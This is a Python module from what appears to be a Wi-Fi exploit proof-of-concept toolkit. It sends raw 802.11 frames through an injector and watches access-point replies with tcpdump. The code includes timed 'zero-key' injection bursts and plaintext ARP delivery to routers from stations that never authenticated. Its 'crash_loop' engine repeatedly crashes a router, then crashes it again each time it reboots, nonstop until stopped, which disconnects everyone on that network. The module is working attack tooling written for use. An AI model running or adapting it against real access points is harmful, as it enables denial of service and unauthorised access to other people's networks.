"""Send raw 802.11 frames through ./inject and receive the access point's frames through tcpdump.

Sending needs the `inject` program built from inject.c (run as root or with CAP_NET_RAW) and a monitor-mode
interface tuned to the access point's channel. Receiving runs `tcpdump -w -` on the same interface.
Monitor-mode injection does not acknowledge the access point's frames, so the access point retransmits them;
duplicates are expected and harmless.
"""
import argparse, os, queue, shutil, struct, subprocess, sys, tempfile, threading, time
from . import dot11 as d

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def injector_supports_batch(path):
    """True when `path` is an executable injector with the multi-frame --frame interface."""
    if not os.path.isfile(path) or not os.access(path, os.X_OK): return False
    try:
        r = subprocess.run([path], capture_output=True, text=True, timeout=2)
    except (OSError, subprocess.SubprocessError):
        return False
    return '--frame' in (r.stdout + r.stderr)


def now(): return time.strftime('%H:%M:%S', time.gmtime()) + '.%03d' % (time.time() % 1 * 1000)
def say(*a): print(now(), *a, flush=True)


def base_parser(doc, ssid=True, sta_default='02:00:00:00:01:01'):
    p = argparse.ArgumentParser(description=doc, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument('--iface', required=True, help='monitor-mode interface tuned to the AP channel')
    p.add_argument('--bssid', required=True, help='BSSID of the network under test')
    if ssid: p.add_argument('--ssid', required=True, help='SSID of that network')
    p.add_argument('--sta', default=sta_default, help='station address to send from (default %(default)s)')
    p.add_argument('--channel', type=int, default=None, metavar='N',
                   help='channel the AP is on (filled in by run.py); the crash loop re-tunes here if the\n'
                        'interface drifts off it mid-attack, so a silent air is not mistaken for a crash')
    p.add_argument('--inject', default=os.path.join(HERE, 'inject'), help='path of the inject program')
    p.add_argument('--inject-rate', type=int, default=2, metavar='N',
                   help='injection rate in 500 kbit/s units (default %(default)s; 2 = 1 Mbit/s)')
    p.add_argument('--tcpdump', default=os.environ.get('TCPDUMP', 'tcpdump'), help='tcpdump binary used for receiving')
    p.add_argument('--dry-run', action='store_true', help='print the frames, send nothing')
    p.add_argument('--technical', action='store_true',
                   help='also print the router-side shell check for researchers (plain English only by default)')
    return p


def radiotap_has_fcs(p):
    """True if the radiotap Flags field says the frame is followed by its 4-byte FCS."""
    try:
        present = struct.unpack_from('<I', p, 4)[0]
        if not present & 2: return False
        off, word = 8, present
        while word & 0x80000000:                    # further present words precede the fields
            word = struct.unpack_from('<I', p, off)[0]; off += 4
        if present & 1: off = ((off + 7) & ~7) + 8  # TSFT: 8 bytes, 8-byte aligned
        return bool(p[off] & 0x10)
    except (struct.error, IndexError):
        return False


class Air:
    def __init__(self, args):
        self.iface, self.bssid, self.dry = args.iface, d.mac(args.bssid), args.dry_run
        self.inject_bin, self.tcpdump = args.inject, args.tcpdump
        self.want_ch = getattr(args, 'channel', None)    # expected channel; drift guard for the crash loop
        self.capture_clients = getattr(args, 'capture_clients', False)
        self.tx_rate = getattr(args, 'inject_rate', 2)
        self.q = queue.Queue(); self.proc = None; self.last_beacon = None; self.beacons = 0
        self.beacon_info = {}; self.last_deauth = None; self.deauths = {}; self.tx_bssids = {self.bssid}
        self.tmp = tempfile.mkdtemp(prefix='mtkpoc-')
        self.batch_inject = None; self.batch_required = False; self._batch_warned = False
        self.dead = False          # set when the capture reader exits (EOF, error, or close())
        # Wall-to-monotonic offset is constant for the life of the process; compute it once instead
        # of redoing time.monotonic() - time.time() on every received frame.
        self._wall_to_mono = time.monotonic() - time.time()
        self.stats = dict(tx_frames=0, tx_batches=0, rx_frames=0, rx_beacons=0, rx_data=0,
                          rx_protected=0, rx_eapol=0, rx_deauth=0)
        self._stats_lock = threading.Lock()

    def stats_snapshot(self):
        with self._stats_lock: return dict(self.stats)

    def _bump(self, **counts):
        with self._stats_lock:
            for key, value in counts.items(): self.stats[key] += value

    def require_batch(self):
        """Require the low-latency multi-frame injector; fail before transmitting if it is stale."""
        self.batch_required = True
        if self.dry: return
        if self.injector_batch_support(): return
        raise SystemExit(
            '%s does not support multi-frame --frame injection. The zero-key PoC needs it to fit a candidate '
            'burst into the AP\'s one-second nonce window. Rebuild the current injector with '
            '`make -B -C %s`, or pass `--inject %s`.' % (self.inject_bin, HERE, os.path.join(HERE, 'inject')))

    def injector_batch_support(self):
        if self.batch_inject is None: self.batch_inject = injector_supports_batch(self.inject_bin)
        return self.batch_inject

    # ---- transmit ----
    def allow_tx(self, bssid):
        self.tx_bssids.add(bssid)

    def send(self, frame, what='', bssid=None):
        bssid = self.bssid if bssid is None else bssid
        if bssid not in self.tx_bssids: raise SystemExit('refusing to send: BSSID is not enabled for this run')
        if frame[4:10] != bssid: raise SystemExit('refusing to send: Address 1 is not the selected BSSID')
        if self.dry:
            print('DRY-RUN %-34s %s' % (what, frame.hex())); return True
        path = self._write_frame('f.hex', frame)
        r = self._inject([path], bssid, gap_ms=1, legacy=True)
        if r.returncode: raise SystemExit('inject failed: ' + (r.stderr or r.stdout).strip())
        self._bump(tx_frames=1, tx_batches=1)
        return True

    def send_many(self, frames, what='', bssid=None, gap_ms=1):
        """Send frames in order with one injector process.

        An old injector can still be used by the simple proofs, but the fallback is loud. The zero-key PoC calls
        require_batch(), because one process per frame cannot fit inside the AP's nonce lifetime.
        """
        frames = list(frames)
        bssid = self.bssid if bssid is None else bssid
        if bssid not in self.tx_bssids: raise SystemExit('refusing to send: BSSID is not enabled for this run')
        for frame in frames:
            if frame[4:10] != bssid: raise SystemExit('refusing to send: Address 1 is not the selected BSSID')
        if not frames: return True
        if len(frames) == 1: return self.send(frames[0], what, bssid)
        if self.dry:
            for i, frame in enumerate(frames):
                print('DRY-RUN %-34s %s' % ('%s [%d/%d]' % (what, i + 1, len(frames)), frame.hex()))
            return True
        if not self.injector_batch_support():
            if self.batch_required: self.require_batch()
            if not self._batch_warned:
                say('WARNING: %s has no multi-frame --frame support; falling back to one process per frame. '
                    'Rebuild with `make -B -C %s` for batched injection.' % (self.inject_bin, HERE))
                self._batch_warned = True
            for frame in frames: self.send(frame, what, bssid)
            return True
        paths = [self._write_frame('f%d.hex' % i, frame) for i, frame in enumerate(frames)]
        r = self._inject(paths, bssid, gap_ms=gap_ms, legacy=False)
        if r.returncode and 'unknown or incomplete option' in (r.stderr or r.stdout):
            self.batch_inject = False
            if self.batch_required: self.require_batch()
            for frame in frames: self.send(frame, what, bssid)
            return True
        if r.returncode: raise SystemExit('inject failed: ' + (r.stderr or r.stdout).strip())
        self._bump(tx_frames=len(frames), tx_batches=1)
        return True

    def _write_frame(self, name, frame):
        path = os.path.join(self.tmp, name)
        with open(path, 'w') as f: f.write(' '.join('%02x' % b for b in frame) + '\n')
        return path

    def _inject(self, paths, bssid, gap_ms, legacy):
        cmd = [self.inject_bin, '--if', self.iface, '--to', d.macs(bssid)]
        for path in paths: cmd += ['--hex' if legacy else '--frame', path]
        cmd += ['--count', '1', '--gap-ms', str(gap_ms), '--rate-500k', str(self.tx_rate)]
        return subprocess.run(cmd, capture_output=True, text=True)

    # ---- receive ----
    def listen(self, *extra_bssids):
        """Start receiving the selected BSS; capture_clients also includes client-to-AP frames."""
        if self.dry or self.proc: return
        bssids = [self.bssid] + [b for b in extra_bssids if b != self.bssid]
        if self.capture_clients:
            filt = ' or '.join('(wlan addr2 %s or wlan addr1 %s)' % (d.macs(b), d.macs(b)) for b in bssids)
        else:
            filt = ' or '.join('wlan addr2 ' + d.macs(b) for b in bssids)
        self.proc = subprocess.Popen([self.tcpdump, '-i', self.iface, '--immediate-mode', '-U', '-w', '-', filt],
                                     stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        threading.Thread(target=self._reader, daemon=True).start()
        time.sleep(1.0)
        if self.proc.poll() is not None: raise SystemExit('tcpdump exited; is the interface in monitor mode and are you allowed to capture?')

    def _reader(self):
        # Any unexpected exception used to kill the reader thread silently, leaving callers blocked
        # on self.q.get() forever. Now we set self.dead so they can detect capture death.
        try:
            f = self.proc.stdout; h = f.read(24)
            if len(h) < 24: return
            magic = h[:4]
            if magic == b'\xd4\xc3\xb2\xa1': endian, scale = '<', 1000000
            elif magic == b'\x4d\x3c\xb2\xa1': endian, scale = '<', 1000000000
            elif magic == b'\xa1\xb2\xc3\xd4': endian, scale = '>', 1000000
            elif magic == b'\xa1\xb2\x3c\x4d': endian, scale = '>', 1000000000
            else: return
            link = struct.unpack(endian + 'I', h[20:24])[0]
            while True:
                rh = f.read(16)
                if len(rh) < 16: return
                sec, frac, n = struct.unpack(endian + 'III', rh[:12]); p = f.read(n)
                if len(p) < n: return
                if link == 127 and len(p) >= 8:
                    has_fcs = radiotap_has_fcs(p)
                    p = p[struct.unpack('<H', p[2:4])[0]:]                                 # strip radiotap
                    if has_fcs and len(p) >= 28: p = p[:-4]      # frames are handled without FCS (CCMP MIC is last)
                if len(p) < 24: continue
                mono = sec + frac / scale + self._wall_to_mono
                is_data = p[0] & 0x0c == 0x08
                is_beacon = p[0] == 0x80
                is_deauth = p[0] in (0xa0, 0xc0) and p[10:16] == self.bssid
                is_protected = is_data and bool(p[1] & 0x40)
                is_eapol = is_data and not is_protected and d.eapol_key_of(p) is not None
                self._bump(rx_frames=1, rx_beacons=int(is_beacon), rx_data=int(is_data),
                           rx_protected=int(is_protected), rx_eapol=int(is_eapol), rx_deauth=int(is_deauth))
                if p[0] == 0x80:
                    wall = mono - self._wall_to_mono; self.last_beacon = wall; self.beacons += 1
                    tsf = d.beacon_tsf(p)
                    if tsf is not None: self.beacon_info[p[10:16]] = (mono, wall, tsf)
                    continue
                if is_deauth:
                    self.last_deauth = (mono, d.reason_of(p), p[4:10])
                    self.deauths[p[4:10]] = (mono, d.reason_of(p))
                self.q.put((mono, p))
        except Exception:
            pass
        finally:
            self.dead = True

    def deauth_mark(self, sta):
        """Last AP-to-STA deauthentication seen for `sta`, or None."""
        return self.deauths.get(sta)

    def wait_timed(self, pred, timeout=2.0, since=None):
        """First matching frame as (frame, pred result, monotonic receive time), or (None, None, None).

        Frames received before the monotonic timestamp `since` are ignored.
        """
        if self.dry: return None, None, None
        end = time.monotonic() + timeout
        while True:
            left = end - time.monotonic()
            if left <= 0: return None, None, None
            try: mono, p = self.q.get(timeout=left)
            except queue.Empty: return None, None, None
            if since is not None and mono < since: continue
            v = pred(p)
            if v is not None and v is not False: return p, v, mono

    def wait(self, pred, timeout=2.0):
        """First received frame for which pred(frame) is true (not None/False); returns (frame, pred result) or (None, None)."""
        p, v, _ = self.wait_timed(pred, timeout)
        return p, v

    def to(self, sta, fn):
        """Predicate: frame addressed to `sta` for which fn(frame) is not None."""
        return lambda p: fn(p) if p[4:10] == sta else None

    def watch_beacons(self, seconds):
        """Report whether the access point keeps beaconing for `seconds`. Returns the age of the last beacon at the end."""
        if self.dry: return None
        end = time.time() + seconds
        while time.time() < end:
            time.sleep(1)
            age = None if self.last_beacon is None else time.time() - self.last_beacon
            say('last beacon %s' % ('never seen' if age is None else '%.1f s ago' % age))
        return None if self.last_beacon is None else time.time() - self.last_beacon

    def close(self):
        if self.proc:
            self.proc.terminate()
            try: self.proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                self.proc.kill(); self.proc.wait()
        # The tempdir holds every hex frame written for the injector. Over a long run (the zero-key
        # PoC can write hundreds of fNN.hex files) this leaks disk; clean it up here.
        shutil.rmtree(self.tmp, ignore_errors=True)


def open_auth(air, sta, seq=1, bssid=None):
    """Open System authentication; returns the status code from the access point (None if no answer seen)."""
    bssid = air.bssid if bssid is None else bssid
    sent = time.monotonic()
    air.send(d.auth(bssid, sta, seq=seq), 'authentication (open system)', bssid=bssid)
    _, v, _ = air.wait_timed(air.to(sta, d.auth_fields), 1.0, since=sent)
    return None if v is None else v[2]


def associate(air, sta, ssid, elements, capab=0x1431, seq=2, what='association request', bssid=None, want=None):
    """Send one association request; return (status, AID) from the freshest matching response.

    If `want` is given, responses that do not satisfy it are skipped until the timeout. The last response seen is
    returned, so a refused request still reports its actual status.
    """
    bssid = air.bssid if bssid is None else bssid
    sent = time.monotonic()
    air.send(d.assoc_req(bssid, sta, ssid, elements, capab=capab, seq=seq), what, bssid=bssid)
    end, last = time.monotonic() + 1.5, None
    while True:
        left = end - time.monotonic()
        if left <= 0: return last
        _, v, _ = air.wait_timed(air.to(sta, d.assoc_resp_fields), left, since=sent)
        if v is None: return last
        last = v
        if want is None or want(v): return v


def wait_eapol(air, sta, want, timeout=3.0):
    """Wait for an unencrypted EAPOL-Key frame from the access point whose Key Information satisfies want(info)."""
    def pred(p):
        k = d.eapol_key_of(p)
        return k if k and want(k['info']) else None
    _, k = air.wait(air.to(sta, pred), timeout)
    return k


def wait_arp_reply(air, sta, timeout=3.0, since=None):
    """Wait for an ARP reply (From-DS) addressed to `sta`; returns (frame, arp) or (None, None).

    This is the over-the-air verification for the plaintext-data proofs (01 --arp and 04): when the
    router's network stack answers the unencrypted ARP request from a station that never finished
    the login, that reply proves the frame was delivered — no need to log into the router and run
    `grep /proc/net/arp`.
    """
    def pred(p):
        if (p[1] & 3) != 2: return None                     # From-DS only
        a = d.arp_of(p)
        return a if a and a['op'] == 2 else None
    p, v, _ = air.wait_timed(air.to(sta, pred), timeout, since=since)
    return p, v


def arp_rounds(air, sta, sip, tip, rounds=3, timeout=3.0, what='plaintext ARP request'):
    """Send bursts of plaintext ARP requests and wait for the router's reply, retrying.

    This is the built-in replacement for the old manual router check (`grep /proc/net/arp`): the
    reply itself is the proof that the unencrypted frame reached the router's network stack. Some
    routers answer late, and monitor mode does not acknowledge frames, so the burst is re-sent up
    to `rounds` times, waiting `timeout + round` seconds each time, before giving up. Returns the
    ARP reply dict, or None when the router stayed silent through every round.
    """
    for r in range(rounds):
        sent = time.monotonic()
        for k in range(3):
            air.send(d.arp_request(air.bssid, sta, sip, tip, seq=0x20 + 3 * r + k), what)
            time.sleep(0.05)
        if air.dry: return None                     # dry-run: one burst printed, listening skipped
        frame, arp = wait_arp_reply(air, sta, timeout=timeout + r, since=sent)
        if arp is not None: return arp
    return None


def arp_fallback_hint(mac, technical):
    """What to print when no ARP reply was heard: a plain-English optional check.

    A normal user never sees a shell command; the `grep` on the router is shown only in technical
    mode (run.py passes --technical when the menu is in the technical view).
    """
    s = ('OPTIONAL check (only for users who can log into the router): open its admin web page and\n'
         '        look for %s in the list of connected devices / the ARP table.' % mac)
    if technical:
        s += ('\n        On the router\'s own command line the same check is: grep -i %s /proc/net/arp' % mac)
    return s


# --- The crash-router engine: repeat a crash sequence, watch the beacons, report ----------

CRASH_QUIET_SECS = 5.0    # no beacons for this long -> the AP is down (they normally arrive ~10/s)
CRASH_RETRY_SECS = 12.0   # pause between crash sequences while the AP keeps beaconing


def parse_loop_duration(s):
    """'inf' / 'forever' / '' -> None (nonstop, until Ctrl-C); a plain number -> seconds."""
    t = (s or '').strip().lower()
    if t in ('', 'inf', 'infinite', 'forever', 'nonstop'): return None
    try: v = float(t)
    except ValueError:
        raise SystemExit("--duration: expected 'inf' (nonstop until Ctrl-C) or a number of seconds, got %r" % s)
    if v < 1: raise SystemExit('--duration must be at least 1 second; use inf for nonstop')
    if v > 86400: raise SystemExit('--duration must be at most 86400 (24 h); use inf for nonstop')
    return v


def _fmt_secs(s):
    """Elapsed time for the crash report: '12.5 s' or '3:07'."""
    return '%d:%02d' % (int(s) // 60, int(s) % 60) if s >= 60 else '%.1f s' % s


def _iw(iface, *args):
    try:
        return subprocess.run(['iw', 'dev', iface] + list(args), capture_output=True, text=True, timeout=3)
    except (OSError, subprocess.SubprocessError):
        return None


def retune_if_drifted(air):
    """False-crash guard: before believing a silent air, check the interface is still on the AP's
    channel. NetworkManager reclaiming the interface mid-attack looks EXACTLY like a crashed
    router on the air. Returns True when a retune was attempted (run.py passes --channel for
    this; without it there is nothing to compare against and nothing is done)."""
    if not getattr(air, 'want_ch', None): return False
    r = _iw(air.iface, 'info')
    if r is None or r.returncode: return False
    ch = None
    for line in r.stdout.splitlines():
        if line.strip().startswith('channel '):
            try: ch = int(line.split()[1])
            except (IndexError, ValueError): pass
    if ch == air.want_ch: return False
    say('PROBLEM: %s drifted off channel %d (iw says channel %s) — retuning; the silent air so far\n'
        'is NOT proof of a crash' % (air.iface, air.want_ch, ch))
    _iw(air.iface, 'set', 'channel', str(air.want_ch))
    return True


def crash_loop(air, duration, attempt, quiet_secs=CRASH_QUIET_SECS, retry_wait=CRASH_RETRY_SECS):
    """Keep crashing the access point until Ctrl-C, the time running out, or the capture dying.

    The engine behind the menu's CRASH-the-router attacks (proofs 05 and 06 with --duration).
    `attempt()` transmits one complete crash sequence; the beacons decide the state:

      - silence longer than `quiet_secs`   the AP crashed: announced with a large banner — the
        user's signal to press Ctrl-C — then watched while it reboots
      - beacons coming back                the router rebooted; the next attempt goes out
        immediately, so nonstop mode keeps the router down for as long as it runs
      - beacons continuing after a crash   the sequence did not take; retried every `retry_wait` s

    `duration` None = NONSTOP until Ctrl-C; a number of seconds ends the attack there. Every 30 s
    the interface's channel is re-checked, so a drift is reported instead of being read as a
    crash. Returns stats: attempts, crashes, reboots, first_crash, secs, stopped_by, down.
    """
    stats = dict(attempts=0, crashes=0, reboots=0, first_crash=None, secs=0.0, stopped_by='', down=False)
    if air.dry:
        print('dry-run: one crash sequence is printed below; nothing is sent and nothing is watched')
        attempt()
        stats.update(attempts=1, stopped_by='dry-run')
        return stats
    print('\nCrash attack: %s. The crash sequence repeats until the router goes\ndown — and again after every reboot.'
          % ('nonstop until you stop it (Ctrl-C)' if duration is None else 'for %g s' % duration))
    t0 = time.monotonic()
    next_attempt, next_status, next_drift = t0, t0 + 2.0, t0 + 10.0
    down_since, beacon_note = None, False
    try:
        while True:
            mono, now = time.monotonic(), time.time()
            stats['secs'] = mono - t0
            if air.dead:
                stats['stopped_by'] = 'capture died'
                print('\nThe capture died — the beacons can no longer be watched; stopping.')
                break
            if duration is not None and mono - t0 >= duration:
                stats['stopped_by'] = 'time'
                break
            # periodic channel check: silent air must mean a crashed router, not a drifted
            # interface — NetworkManager taking the card back mid-attack is the classic cause
            if mono >= next_drift:
                next_drift = mono + 30.0
                retune_if_drifted(air)
            # --- send the next crash sequence while the AP is up ---
            if down_since is None and mono >= next_attempt:
                stats['attempts'] += 1
                say('crash attempt %d' % stats['attempts'])
                try:
                    attempt()
                except SystemExit as e:
                    stats['stopped_by'] = 'injector failed'
                    print('\n%s' % e)
                    break
                next_attempt = time.monotonic() + retry_wait
                next_status = min(next_status, time.monotonic() + 1.0)
            # --- state from the beacons ---
            age = None if air.last_beacon is None else now - air.last_beacon
            if age is not None and age > quiet_secs and stats['attempts']:
                if down_since is None:
                    down_since = mono
                    stats['crashes'] += 1
                    if stats['first_crash'] is None: stats['first_crash'] = mono - t0
                    print('\n' + '*' * 76)
                    print('**  THE ROUTER HAS CRASHED — its beacons stopped %.0f s ago.' % age)
                    print('**  It is down and rebooting now (usually back within 1-2 minutes).')
                    print('**  Press Ctrl-C to stop the attack here — or leave it running and it')
                    print('**  will crash the router again the moment it comes back.')
                    print('*' * 76)
                elif mono >= next_status:
                    next_status = mono + 5.0
                    say('router still down (no beacons for %.0f s) — rebooting' % age)
            elif down_since is not None:
                stats['reboots'] += 1
                print('\nThe router is BACK UP (%.0f s after the crash) — crashing it again (attempt %d).'
                      % (mono - down_since, stats['attempts'] + 1))
                down_since = None
                next_attempt = mono
                next_status = mono + 2.0
            elif mono >= next_status:
                next_status = mono + 3.0
                if age is None and stats['attempts'] >= 3 and not beacon_note:
                    beacon_note = True
                    print('\n  NOTE: no beacon from this access point has been heard at all, so the air cannot\n'
                          '  show whether it is up or down. The crash attempts are still transmitted; check\n'
                          '  that the interface is in monitor mode on the AP\'s channel (retuned above if it\n'
                          '  had drifted).')
                state = 'last beacon %.1f s ago' % age if age is not None else 'no beacon heard yet'
                say('router up (%s) | attempts %d | next try in %.0f s'
                    % (state, stats['attempts'], max(0.0, next_attempt - mono)))
            time.sleep(0.25)
    except KeyboardInterrupt:
        stats['stopped_by'] = 'Ctrl-C'
    stats['secs'] = time.monotonic() - t0
    stats['down'] = down_since is not None
    stats['ever_beacon'] = air.last_beacon is not None
    if not stats['stopped_by']: stats['stopped_by'] = 'end'
    _crash_report(stats)
    return stats


def _crash_report(stats):
    """Plain-English verdict at the end of a crash attack: did the router actually go down?"""
    print()
    title = 'Crash attack over'
    if stats['stopped_by'] == 'Ctrl-C': title += ' (stopped with Ctrl-C)'
    elif stats['stopped_by'] == 'time': title += ' (the time you set ran out)'
    elif stats['stopped_by'] == 'capture died': title += ' (the capture died)'
    elif stats['stopped_by'] == 'injector failed': title += ' (the injector failed)'
    print('%s — %s, %d attempt(s), %d crash(es) confirmed, %d reboot(s) seen.'
          % (title, _fmt_secs(stats['secs']), stats['attempts'], stats['crashes'], stats['reboots']))
    delivered = stats['stopped_by'] != 'injector failed'
    if stats['crashes']:
        print('RESULT: beacons STOPPED — the router CRASHED (confirmed %d time(s); the first crash came %.0f s\n'
              '  after the attack started). Every crash reboots it and disconnects everyone on it; it is\n'
              '  %s now.' % (stats['crashes'], stats['first_crash'] or 0.0,
                             'still down and rebooting' if stats['down'] else 'back up'))
    elif stats['attempts'] and delivered and not stats.get('ever_beacon', True):
        print('RESULT: inconclusive — no beacon from this access point was ever heard, so the air cannot\n'
              '  show whether it stayed up or went down. Check monitor mode, the channel and the signal,\n'
              '  then run the attack again.')
    elif stats['attempts'] and delivered:
        print('RESULT: access point still beaconing — it stayed up through %d crash attempt(s). Either this\n'
              '  bug does not affect it, or the frames never reached it (move closer and try again).'
              % stats['attempts'])
